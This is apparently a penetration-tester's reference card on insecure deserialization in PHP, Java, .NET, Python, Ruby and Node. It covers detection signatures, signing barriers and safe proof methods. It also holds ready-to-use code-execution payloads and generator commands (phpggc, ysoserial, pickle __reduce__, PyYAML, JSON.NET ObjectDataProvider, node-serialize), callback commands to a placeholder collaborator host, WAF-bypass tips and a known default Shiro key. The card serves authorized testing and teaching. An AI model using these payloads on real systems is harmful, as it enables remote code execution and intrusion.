# Payload Card — Insecure Deserialization

> **Use with:** [vulns/12-deserialization.md](../vulns/12-deserialization.md) · [vulns/19-prototype-pollution-client-side.md](../vulns/19-prototype-pollution-client-side.md) · [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md) · **Safety:** Deserialization exploits often trigger RCE via gadget chains. Use labs/authorized scopes only for RCE; benign probes first (detect format/signing, cause harmless errors/timing/DNS callbacks). Do not attack shared production systems with memory-corrupting/RCE gadget chains; avoid persistence; clean up.

---

## 0. Quick workflow

```text
1. Identify serialized data in requests/responses/cookies/tokens/hidden fields/files/message queues:
   - PHP: O:4:"User":2:{...}, a:2:{...}, s:3:"abc";
   - Java: rO0AB... (base64 of 0xAC 0xED 0x00 0x05), H4sI... (gzip), JRMP, ViewState (ASP.NET)
   - .NET: AAEAAAD/////... (BinaryFormatter base64), JSON.NET TypeNameHandling, DataContractSerializer, LosFormatter/ViewState
   - Python pickle: gASV... base64 (0x80 0x04...), raw \x80\x04; PyYAML !!python/object tags
   - Ruby Marshal: base64 BAh... (0x04 0x08), YAML (Psych) object tags
   - Node: JSON with __proto__/constructor (prototype pollution; [19]), node-serialize IIFE _$$ND_FUNC$$_
   - JSON polymorphism/type fields: Jackson @class/type, .NET TypeNameHandling $type, Fastjson @type, Kryo, Hessian, AMF
2. Determine format + whether data is signed/encrypted/validated (cookie MAC, HMAC, session, ViewState MAC)
3. Benign tests: alter non-security values (role flag, price, username) to see whether a signature/MAC is enforced;
   trigger controlled errors to learn classes/libraries/versions
4. For RCE: use generator tools (ysoserial, ysoserial.net, phpggc, marshalsec, etc.) matching app libraries/versions; 
   lab-first; benign callback/marker command; no destructive payloads
5. Prove impact minimally (marker/DNS callback), cleanup, report with gadget chain explanation and fix
```

---

## 1. Detecting serialized data

### 1.1 Signatures and magic bytes

| Format | Raw/prefix | Base64/encoded | Notes |
|---|---|---|---|
| PHP `serialize()` | `O:`, `a:`, `s:`, `i:`, `b:`, `C:` | Often plain or base64 | `O:8:"stdClass":...`; objects (`O:`) trigger `__wakeup`/`__destruct`; arrays/strings don't alone |
| PHP `phar` | `phar://` path; file starts with stub + manifest | Uploaded image/zip with phar | Metadata auto-deserialized on file ops in PHP < 8.0; PHP 8.0+ stopped auto-unserializing metadata |
| Java serialized | `0xAC 0xED 0x00 0x05` (`¬í\0\5`) | `rO0AB...` (base64), `H4sI...` (gzip+base64) | `ObjectInputStream.readObject()`; gadget chains (CommonsCollections, Spring, Groovy, etc.) |
| Java XMLDecoder | `<java version=... class="java.beans.XMLDecoder">` | XML | `XMLDecoder.readObject()` RCE via `<object class="java.lang.ProcessBuilder">` etc. |
| Java JSON (Jackson) | `["java.util.HashMap",...]` or `{"@type":...}` | JSON | Default typing / polymorphic typing (`@class`, `@type`, `@c`) |
| Java Hessian | binary `H\x02\x00...` (Hessian 2.0) or `c\x01\x00...` (Hessian 1.0 call) | often base64/hex | Framework-specific (Hessian/Burlap) |
| .NET BinaryFormatter | `0x00 0x01 0x00 0x00 0x00 0xFF...` | `AAEAAAD/////...` | `BinaryFormatter.Deserialize`; ysoserial.net gadgets |
| .NET ViewState | hidden `__VIEWSTATE` base64 | `__VIEWSTATE`, `__VIEWSTATEGENERATOR`, `__EVENTVALIDATION` | If MAC is disabled (`enableViewStateMac=false`) or the machineKey is leaked/known, craft with the ysoserial.net `ViewState` plugin; otherwise forgery requires a MAC bypass or key leak |
| .NET JSON.NET | `$type` in JSON | JSON | `TypeNameHandling` enabled; ysoserial.net `-f Json.Net` |
| .NET DataContractSerializer | XML with `z:Type`, `z:Assembly` | XML | Attacker-controlled type metadata can reach gadget chains when the resolver allows it |
| .NET SoapFormatter | SOAP XML | XML | legacy |
| Python pickle | `0x80` protocol byte (`\x80\x04`...) | `gASV...`, `gAJ...` | `pickle.loads`; `__reduce__` RCE |
| Python PyYAML | `!!python/object/apply:os.system` etc. | YAML | `yaml.load` (unsafe; `safe_load` not vulnerable) |
| Ruby Marshal | `0x04 0x08` | `BAh...` | `Marshal.load`; gadget chains (Rails/ActiveSupport etc.) |
| Ruby YAML (Psych) | `--- !ruby/object:...` | YAML | `YAML.load` (older unsafe; newer `safe_load` default in Psych 4) |
| Node node-serialize | `_$$ND_FUNC$$_function(){...}()` | JSON string | IIFE eval on deserialize |
| Node JSON prototype pollution | `{"__proto__":...}` | JSON | See [19](../vulns/19-prototype-pollution-client-side.md); server-side gadgets |
| Perl Storable | `Storable` binary | base64 | Rare; gadget chains |
| Common serialized blobs | base64 blobs in cookies/params/headers | decode to check magic | Try base64 decode → gzip (`H4sI`) → base64 decode again |

**Quick detection commands (lab/safe):**

```bash
echo 'rO0AB...' | base64 -d | xxd | head        # starts AC ED 00 05: Java serialized stream
echo 'gASV...' | base64 -d | xxd | head         # starts 80 04/05: Python pickle
echo 'BAh...' | base64 -d | xxd | head          # starts 04 08: Ruby Marshal
echo 'AAEAAAD/////...' | base64 -d | xxd | head # starts 00 01 00 00 00 FF: .NET BinaryFormatter
```

### 1.2 Where it lives

- Cookies, hidden form fields, custom headers (`X-Session`, `X-Data`), API tokens, OAuth state, remember-me, view state.
- Request bodies `application/x-php-serialized`, `application/x-java-serialized-object`, JSON with type fields, YAML/Ruby/PHP forms.
- Uploaded files processed by deserializers: `.ser`, `.pickle`, `.pkl`, `.phar`, `.session`, ViewState, `.yaml`, `.xml`, and XML-based formats such as XStream or XMLDecoder input.
- Message queues (RabbitMQ/AMQP, JMS, Kafka), cache entries (Redis/Memcached serialized sessions), RPC protocols (Java RMI/JMX, Hessian, AMF), WebSocket messages, webhooks.
- Session storage files: PHP session files (`sess_*`), Java session serialized blobs. Flask's default session cookie is itsdangerous-signed JSON, not pickle (very old Flask releases used pickle); Flask-Session with Redis/filesystem backends may use pickle. Django signed cookies are JSON; custom session backends may still serialize.
- **PHP PHAR:** uploaded file with a `phar://` trigger (file operations such as `file_exists`, `getimagesize`, `filesize`, `md5_file`, `include`). In PHP < 8.0, phar metadata is unserialized automatically during these file operations, so an app gadget chain is needed. PHP 8.0 removed automatic metadata unserialization.

---

## 2. Format-specific payloads

### 2.1 PHP `serialize()` / POP chains

Simple probes (safe; cause error/type changes to learn classes):

```php
O:8:"stdClass":0:{}
a:1:{s:4:"role";s:5:"admin";}
O:4:"User":2:{s:4:"name";s:5:"test";s:4:"role";s:5:"admin";}
```

**Native PHP magic-method gadgets depend on app code.** Build with **phpggc** (ambionics/phpggc) for frameworks/libraries (Laravel, Symfony, Monolog, Guzzle, Doctrine, Slim, Drupal, WordPress, Magento, Yii, etc.):

```bash
# List gadget chains and their affected versions (phpggc -l, or filter: phpggc -l laravel)
phpggc -l
# Generate a serialized payload for a matching framework version (lab/authorized only; benign command)
phpggc Laravel/RCE10 system 'id'
phpggc Monolog/RCE1 system 'id'
# Encoders: base64 (-b), URL (-u), soft URL (-s; keeps payload readable)
phpggc -b Laravel/RCE10 system 'id'
# FastDestruct (-f) forces __destruct right after unserialize()
phpggc -f -s Laravel/RCE10 system 'id'
# PHAR gadget (for phar:// deserialization; requires phar.readonly=0)
php -d phar.readonly=0 phpggc -p phar -o evil.phar Monolog/RCE1 system 'id'
# Polyglot JPEG/PHAR for image-upload + phar:// chains
php -d phar.readonly=0 phpggc -pj dummy.jpg -o polyglot.jpg Monolog/RCE1 system 'id'
```

Notes:
- Chains depend on exact library versions; `phpggc -l` lists the version range for each chain (for example, Laravel/RCE10 covers 5.6.0 through 9.1.8+). Use error leaks or `composer.json` (from LFI/source disclosure) to pick a matching chain, and run `phpggc <chain> --test-payload` in a matching Docker image first.
- `--wrapper` (`-w custom.php`) lets you wrap the object in an array/string if the vulnerable code expects a specific shape; see the phpggc README.
- **File write/read gadgets** need no command execution and make safer proofs: phpggc lists `File write` chains such as `Doctrine/FW1`, `Doctrine/FW2`, `SwiftMailer/FW1` (e.g., `phpggc SwiftMailer/FW1 /path/target.php /tmp/source.txt` writes the contents of a local file), and `File read` chains such as `CodeIgniter4/FR1`. Check `-l` for chains matching the target's libraries.
- Raw `O:` injection into cookies: if the cookie is `base64(serialize($data))` and has no HMAC, swap in your payload. If it is HMAC-signed or encrypted (`itsdangerous`, Laravel `APP_KEY`, Flask `SECRET_KEY`, .NET machineKey), you need the key from a leak ([vulns/21](../vulns/21-information-disclosure-secrets-misconfig.md)); test with your own lab secret and use the framework's signer/encrypter (flask-unsign, itsdangerous, Laravel encrypter) to produce a valid blob.

**PHP object injection patterns (source review / source disclosure):**
- `__destruct`, `__wakeup`, `__toString`, `__call`, `__invoke`, `__get`/`__set`, `__unserialize` magic methods calling dangerous sinks (`system`, `exec`, `eval`, `include`, `file_put_contents`, `call_user_func`).
- With source access, trace properties from the magic method to the sink and build a custom serialized object; phpggc also supports custom wrappers and gadgets.

**PHAR deserialization (PHP < 8.0):**
- Create the PHAR with phpggc (`-p phar`, `-p zip`, or `-pj` for a JPEG polyglot); PHP requires `phar.readonly=0` at generation time only.
- Trigger via an LFI include or any file operation on `phar://uploads/x.jpg` (e.g., `file_exists`, `getimagesize`, `md5_file`, `fopen`, `file_get_contents`).
- In PHP < 8.0, the manifest metadata is automatically deserialized when the `phar://` stream is opened by these functions. PHP 8.0 removed automatic metadata unserialization (see the PHP 8.0 UPGRADING notes), so phar deserialization is primarily a legacy PHP 7.x issue; it remains a common CTF/legacy-lab technique.

### 2.2 Java deserialization

**Detect:** base64 `rO0AB` in cookie/param/body; endpoints accepting `application/x-java-serialized-object`; session cookie Java; `RememberMe` cookie (Shiro), Spring HTTP invoker, RMI/JMX.

**Tools/wordlists:**

- **ysoserial** (frohoff) — payload generators: CommonsCollections1–7, CommonsBeanutils1, Spring1/2, Groovy1, Hibernate1/2, Jdk7u21, JRMPClient/JRMPListener, URLDNS (safe DNS probe), C3P0, Clojure, Vaadin, etc.
- **marshalsec** — RMI/JNDI/LDAP reference servers for remote class loading/JNDI attacks (use only in labs; modern JDK blocks remote codebase/JNDI `trustURLCodebase=false`, need local gadget factories).
- **Java Deserialization Scanner** (Burp extension) — detection.
- Alternatives: `ysoserial-all.jar`, `JNDIExploit`/`JYSO` (lab only), `GadgetProbe` (class presence via DNS), `JRMPListener`.

**Safe detection first: URLDNS gadget** (performs DNS lookup only; no code execution):

```bash
java -jar ysoserial.jar URLDNS "http://$COLLAB/javadeser" > urldns.ser
# base64 and inject; watch DNS.
```

**Class presence probing:** GadgetProbe or error messages (`ClassNotFoundException` / `InvalidClassException` reveal missing/present classes). `JRMPClient` makes an outbound TCP connection to your listener without executing code, so it is a safe callback probe (use your own listener/lab).

**RCE gadget chain (lab/authorized only):**

```bash
# Example CommonsCollections1 (needs commons-collections 3.1 on classpath; JDK constraints)
java -jar ysoserial.jar CommonsCollections1 'id' > payload.ser
java -jar ysoserial.jar CommonsBeanutils1 'touch /tmp/7f3a' > payload.ser
# Send raw or base64 depending on endpoint; use a harmless marker/callback command
# DNS/HTTP callback proof e.g. command: curl http://$COLLAB/deser
```

- `ysoserial` chains require specific libraries and JDK versions (`Jdk7u21`, `Jdk8u20` built-in gadget chains for older JDK); command execution may fail on newer JDKs/patched libs; error messages may reveal stack (`InvalidClassException`, `ClassNotFoundException`, `AnnotationInvocationHandler` etc.).
- **JNDI/JRMP chains:** `JRMPClient` causes an outbound JRMP connection to your listener; it proves deserialization via callback but does not execute code unless the listener returns a gadget. `JRMPListener` runs the listener on the attacker side and returns a serialized gadget when the victim connects (needs a second gadget for execution). Modern JDKs (`8u191+`, `11.0.1+`) disable remote codebase loading, and newer JDKs block serialized data in LDAP responses; local gadget chains via marshalsec/`BeanFactory` (Tomcat) are the lab route.
- **Spring/Jackson/Fastjson JSON polymorphism:** when JSON type metadata is accepted, Fastjson `@type` can instantiate classes (e.g., `{"@type":"java.lang.AutoCloseable",...}` or `TemplatesImpl` bytecode gadgets, depending on version and autoType settings). Jackson default typing uses wrapper arrays (`["java.lang.ProcessBuilder",["id"]]`) or `@class`, and exploitation needs a gadget on the classpath (such as `TemplatesImpl` or Spring classes); marshalsec includes Jackson/Fastjson/XStream payload generators. Use a lab and payloads matching the exact library version; never spray public payloads at production.
- **XStream:** XML with class tags; historical CVEs (2013, 2020, 2021) and version-specific blacklists; gadgets depend on the classpath. Use XStream payloads matching the version in a lab.
- **XMLDecoder:** `<java version="1.8.0" class="java.beans.XMLDecoder"><object class="java.lang.Runtime" method="getRuntime"><void method="exec"><string>id</string></void></object></java>` — only relevant if the app passes untrusted input to `XMLDecoder.readObject()`; lab only.

### 2.3 .NET deserialization

- **ViewState:** `__VIEWSTATE` base64; if `enableViewStateMac` disabled/old version or `machineKey` known/leaked (`validationKey`/`decryptionKey` from `web.config`), craft with **ysoserial.net**:
  ```powershell
  # ViewState payload (lab; requires machineKey or disabled MAC)
  ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "cmd /c whoami" --path="/default.aspx" --apppath="/" --generator="<generator>" --validationkey="..." --validationalg="SHA1" --decryptionkey="..." --decryptionalg="AES"
  ```
  Need `__VIEWSTATEGENERATOR` and possibly `--isencrypted`/`--islegacy`/machineKey; use ysoserial.net docs; lab only.
- **BinaryFormatter** (`AAEAAAD...`): endpoint accepts serialized object body (e.g., `.NET Remoting`, legacy APIs, cookie). `ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "cmd /c id"`; JSON.NET `TypeNameHandling` with `$type` (requires app `TypeNameHandling` enabled and gadget types on classpath: `ObjectDataProvider`, `WindowsIdentity`, `PSObject`, `RolePrincipal`, etc.):
  ```json
  {"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework","MethodName":"Start","MethodParameters":{"$type":"System.Collections.ArrayList","$values":["cmd","/c id"]},"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}
  ```
  Use the exact structure emitted by `ysoserial.exe -f Json.Net -g ObjectDataProvider -c "cmd /c id"`; this particular gadget requires WPF (`PresentationFramework`) on the target. Lab only.
- **DataSet/DataTable** (`ObjectDataProvider` or `DataSet` gadget with BinaryFormatter; ysoserial.net), **LosFormatter**, **SoapFormatter**, **NetDataContractSerializer** (`z:Type`/`z:Assembly` in XML), **PSObject**, **XAML** (`ObjectDataProvider` XAML parsing), **SharePoint/Exchange** known gadget chains (ysoserial.net plugins).
- **machineKey leakage** from `web.config` exposure or LFI is a common chain: forge ViewState → RCE; only in authorized scope.
- **TypeConfuseDelegate** is a ysoserial.net gadget that abuses type confusion in generic comparers; it works with BinaryFormatter on many .NET Framework versions and is the usual first choice for lab proofs.

### 2.4 Python pickle / PyYAML

**Pickle exploit structure (conceptual; build with tool in lab):**

```python
import pickle, os, base64

class R:
    def __reduce__(self):
        return (os.system, ("id",))   # BENIGN marker in real tests e.g. "id" / "curl http://$COLLAB/pickle"

payload = base64.b64encode(pickle.dumps(R())).decode()
print(payload)
```

Send as cookie/body depending on the app (`pickle.loads`). Tools: `pickletools.dis` to disassemble opcodes, `pickleassem` to build payloads, or custom `__reduce__` scripts. For a blind callback use `curl http://$COLLAB/pickle` or `nslookup $COLLAB`. Unsupported classes depend on app modules; `__reduce__` payloads that call `os.system` or `subprocess.Popen` rely only on the standard library.

**PyYAML unsafe load:**

```yaml
!!python/object/apply:os.system
- "id"
```

```yaml
!!python/object/apply:subprocess.check_output
- ["id"]
```

```yaml
!!python/object/apply:eval
- "7*7"
```

```yaml
!!python/object/new:tuple
- !!python/object/apply:os.popen
  - "id"
```

- These payloads execute with unsafe loaders (`yaml.load` with the default/unsafe Loader in PyYAML < 6, `yaml.unsafe_load`, or `FullLoader` only for the `python/object/apply` subset it allows). PyYAML 6 requires an explicit Loader, and modern code usually uses `safe_load`. Malformed YAML errors can reveal which loader is in use.
- **Flask cookies**: the default Flask session cookie is itsdangerous-signed JSON, not pickle. If `SECRET_KEY` leaks, forge `role`/`admin` claims ([vulns/14](../vulns/14-auth-session-jwt-oauth-saml.md)). Flask-Session can be configured with filesystem/Redis backends that serialize with pickle; check the config/source.
- **Django signed cookies** use JSON signing, not pickle; a leaked `SECRET_KEY` lets you forge signed data/sessions. Some third-party libraries still use pickle.

### 2.5 Ruby Marshal / YAML

```ruby
# Ruby Marshal gadget chains depend on Rails/ActiveSupport gems; use a lab matching Gemfile.lock.
# Universal Ruby 2.x-3.x gadget research (vakzz): marshal/JSON/YAML payloads built on Gem::Installer / Gem::Package::TarReader.
```

- Tools: **universal Ruby deserialization gadget** (vakzz) generates Marshal/JSON/YAML payloads via `Gem::Installer` and `Gem::Package::TarReader`; other public chains target Rails 3/4/5 and ActiveSupport. Match the target's Ruby and gem versions; use lab/authorized scope only.
- **YAML (`YAML.load` / `Psych`):**
  ```yaml
  --- !ruby/object:Gem::Installer
  i: x
  ```
  Psych 4 (Ruby 3.1+) made `YAML.load` default to `safe_load`, and modern Rails uses safe YAML loading for cookies and messages; older Psych/Rails versions deserialize arbitrary objects. Test against a lab matching the Ruby/Rails version.

### 2.6 Node.js deserialization & prototype pollution

- **node-serialize** (old package): `unserialize()` evaluates function strings with the `_$$ND_FUNC$$_` prefix. A payload such as `{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}` runs the IIFE on deserialize — old apps only; lab.
- **JSON prototype pollution** (`__proto__`/`constructor.prototype`) in server-side merges → logic bypass or RCE gadgets ([vulns/19-prototype-pollution-client-side.md](../vulns/19-prototype-pollution-client-side.md)): test non-destructively on your own instance.
- Other libraries with code-execution gadgets in older versions: `serialize-to-js` (eval), `funcster`, `cryo`, and `js-yaml` with `!!js/function` / `!!js/regexp`.
- **js-yaml** before v4 (and any version using the `DEFAULT_FULL_SCHEMA` / `unsafeLoad`) supported `!!js/function`; js-yaml v4 removed those types and `safeLoad` never allowed them. The payload looks like `!!js/function > function(){...}()`; test in a container with the target's js-yaml version.

### 2.7 Other formats

- **Perl Storable:** `Storable::thaw` on user data → object injection/gadget chains (`DESTROY` and `STORABLE_thaw` hooks); rare.
- **PHP/Java AMF:** Flash remoting deserialization gadgets in legacy apps (AMFPHP, BlazeDS); lab only.
- **Kryo / Hessian / Burlap / XStream (Java):** XStream XML (`<sorted-set>...` dynamic proxies → RCE CVE chains) has a long CVE history; use XStream payloads matching the exact version in a lab. Hessian deserialization is supported by `marshalsec`/research tooling.
- **Apache Avro / Thrift / protobuf:** schema-based; generally not arbitrary object graphs unless app maps types dynamically; still validate.

---

## 3. Signatures / encryption barriers

- **Signed cookies/data:** Flask `itsdangerous`, Django signing, Java `rememberMe` (Shiro AES), .NET machineKey, Laravel encrypted cookies (`APP_KEY`), Rails `secret_key_base`, JWT signature. If HMAC/AES prevents tampering, look for key leak (source/config/`.env`/env vars via LFI/SSRF/Actuator/JS errors), padding oracle, weak key, or use a different unsigned input.
- **PHP signed cookies:** Laravel `APP_KEY` leak → decrypt/encrypt cookies with `laravel_cookie_cracker`/custom crypto; test in lab/authorized. `flask-unsign` cracks weak Flask `SECRET_KEY` from cookie; Django `SECRET_KEY` leak → `django-signing` forge.
- **Shiro rememberMe:** AES key hardcoded per Shiro version (CVE-2016-4437 default key `kPH+bIxk5D2deZiIxcaaaA==` in older versions); tools `shiro-550`, ysoserial + AES CBC encrypt gadget; proof with DNS gadget (URLDNS) first; lab/authorized only. Note: only apps using Apache Shiro.
- **ViewState MAC:** `enableViewStateMac=true` is the default since old ASP.NET patch levels; without the machineKey you cannot forge ViewState normally. Look for a machineKey leak via LFI/source disclosure, legacy configs where validation is disabled, or historical padding-oracle issues (MS10-070, long fixed). Test in a lab.
- **JWT vs serialized:** if the token is a JWT, see [payloads/jwt-oauth.md](jwt-oauth.md); if it is a JWS-signed object, verify how claims are validated.
- **Encrypted PHP session:** keys live in config; a key leak enables forgery in a lab.

---

## 4. Proving impact safely

- **Format confirmation:** base64/hex of decoded blob with magic bytes/first bytes and error behavior; show field/cookie name and server reaction to modified payload (e.g., type error/class not found vs accepted).
- **Safe callback proof (preferred for RCE-capable formats):** `URLDNS` (Java) / DNS-only callback (`ysoserial URLDNS`), `JRMPClient` to your listener (TCP callback), PHP `phpggc` gadget with `curl http://$COLLAB` or benign file-read chain, Python pickle `os.system("curl ...")`, .NET ysoserial.net with `cmd /c nslookup $COLLAB`/HTTP callback — proves code execution without touching sensitive data.
- **Marker command:** `id`/`whoami`/`echo marker`; no webshell, no reverse shell, no persistence; cleanup created temp files/objects; don't run gadget classes that corrupt state or crash app; use one request per test.
- **Class/library identification:** error messages (`ClassNotFoundException`, `InvalidClassException`, stack traces), response timing/differences, library versions from error/headers/source; choose matching gadget chain; avoid probing hundreds of chains on production (each error/log event noise).
- **File read/write gadgets:** read `/etc/hostname` or write marker file in webroot/uploads; verify content; remove file; redact secrets.
- **Severity:** RCE via deserialization = Critical; file read/limited = High/Critical depending; unsigned cookie privilege escalation (e.g., `role=admin`) = Critical; format present but unexploitable without gadget = report as potential/Medium (if untrusted deserialization confirmed, hardening finding). Include gadget classpath/version evidence.

---

## 5. Filter / defense barriers

- **Allowlist deserialization filters (JEP 290):** a Java filter rejects gadget classes, but a broad allowlist (for example, whole framework packages) can still include a usable gadget. Test in a lab; otherwise look at JNDI or non-deserialization paths.
- **Signed data / MAC:** you need the key. Look for leaks in source/config/env/Actuator, brute weak keys (`flask-unsign`, JWT crack), or research padding oracles on AES-CBC cookies (lab).
- **JSON type validation:** if `@type`/`$type` is blocked at the WAF, alternate casing, whitespace, duplicate keys, Unicode escapes, nested types, or arrays may still reach Jackson/Fastjson (`@type` duplicate keys, `$ref`); modern Fastjson has autoType disabled by default. Only pursue when the app itself is exploitable.
- **`pickle` blocked by WAF/base64 filters:** explore other serialized sources (session files, Redis, YAML), compressed/encoded payloads, different protocol versions, and field-level filter gaps; don't flood.
- **PHP `phar://` restrictions:** automatic metadata deserialization was removed in PHP 8.0; check PHP < 8.0 targets or code that calls `Phar::getMetadata()` explicitly; see [payloads/lfi.md](lfi.md).
- **No matching gadget chain:** identify libraries/versions (from source/composer.lock/Maven pom/error/headers/JS/source maps); use GadgetProbe for classes; check non-RCE impact (file read/write gadgets, auth logic property injection, SSRF gadgets, DNS callbacks via URLDNS/JRMPClient); report deserialization exposure as high-risk hardening issue even without RCE proof.
- **Sandboxed/restricted runtimes:** outbound DNS blocked → use timing/error-based/file-write marker; still avoid destructive tests.

---

## 6. Tooling and labs

| Ecosystem | Tools |
|---|---|
| Java | **ysoserial**, **marshalsec**, **GadgetProbe**, **Java Deserialization Scanner** (Burp), **JNDIExploit/JYSO** (lab only), `jdeserialize`, `serialver` |
| PHP | **phpggc** (ambionics) gadget chains and PHAR/polyglot generation; custom serialized objects; `php_filter_chain_generator` for LFI filter chains (separate topic) |
| .NET | **ysoserial.net** (ViewState, BinaryFormatter, Json.NET, DataContractSerializer, XAML, etc.), `ViewGen`, Burp ViewState extensions |
| Python | `pickle`/`pickletools`, custom `__reduce__`, PyYAML unsafe-load payloads, `pickleassem`, `flask-unsign` |
| Ruby | Universal Ruby 2.x-3.x gadget (vakzz), Rails/ActiveSupport chains, Ruby YAML (Psych) payloads |
| Node | `node-serialize` payloads, old `js-yaml` versions, prototype pollution tools ([19](../vulns/19-prototype-pollution-client-side.md)) |
| Labs | PortSwigger Web Security Academy deserialization labs (PHP, Java), **Vulhub** Docker images (Shiro, Fastjson, Jackson, XStream, Java deserialization, PHP frameworks), HackTheBox/TryHackMe deserialization rooms, OWASP Juice Shop (prototype pollution) |

**Lab-safe test harness examples (conceptual):**

```bash
# Generate Java URLDNS payload (DNS-only callback) in lab
java -jar ysoserial.jar URLDNS "http://deser7f3a.$COLLAB/" > urldns.ser
# Send base64 or raw depending on app; watch collaborator/DNS logs.

# Generate PHP gadget (match framework version; command is benign callback/marker)
phpggc -b Laravel/RCE10 system 'curl http://deser7f3a.$COLLAB/php' 
```

Always verify tool versions and gadget applicability in lab containers matching the target stack; public exploit chains can cause errors/crashes if versions mismatch.

---

## 7. References

- [vulns/12-deserialization.md](../vulns/12-deserialization.md) — full methodology, gadget concepts, remediation
- [vulns/19-prototype-pollution-client-side.md](../vulns/19-prototype-pollution-client-side.md) — JS/Node prototype pollution and client-side gadgets
- [payloads/lfi.md](lfi.md) — phar wrapper and LFI chains; [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md)
- PortSwigger Web Security Academy deserialization labs (PHP, Java; "Using application functionality", "Arbitrary object injection"); PayloadsAllTheThings — Insecure Deserialization; HackTricks Deserialization; OWASP Deserialization Cheat Sheet; CWE-502.
- Frohoff **ysoserial** wiki; **marshalsec**; PortSwigger research "Java deserialization vulnerabilities" / "Exploiting JNDI";
- Ambionics **phpggc** README; PHP manual `unserialize`, `phar`, magic methods; research on PHP phar deserialization;
- **ysoserial.net** README (ViewState/BinaryFormatter/Json.NET/DataSet gadgets); .NET deserialization research (Alvaro Muñoz/Oleksandr Mirosh "Friday the 13th: JSON Attacks", ViewState);
- Python pickle/YAML security docs; Ruby Marshal/Psych security; **Ruby 2.x-3.x universal deserialization gadget** (vakzz/research);
- **Vulhub** deserialization environments; Shiro rememberMe (CVE-2016-4437) write-ups (lab).
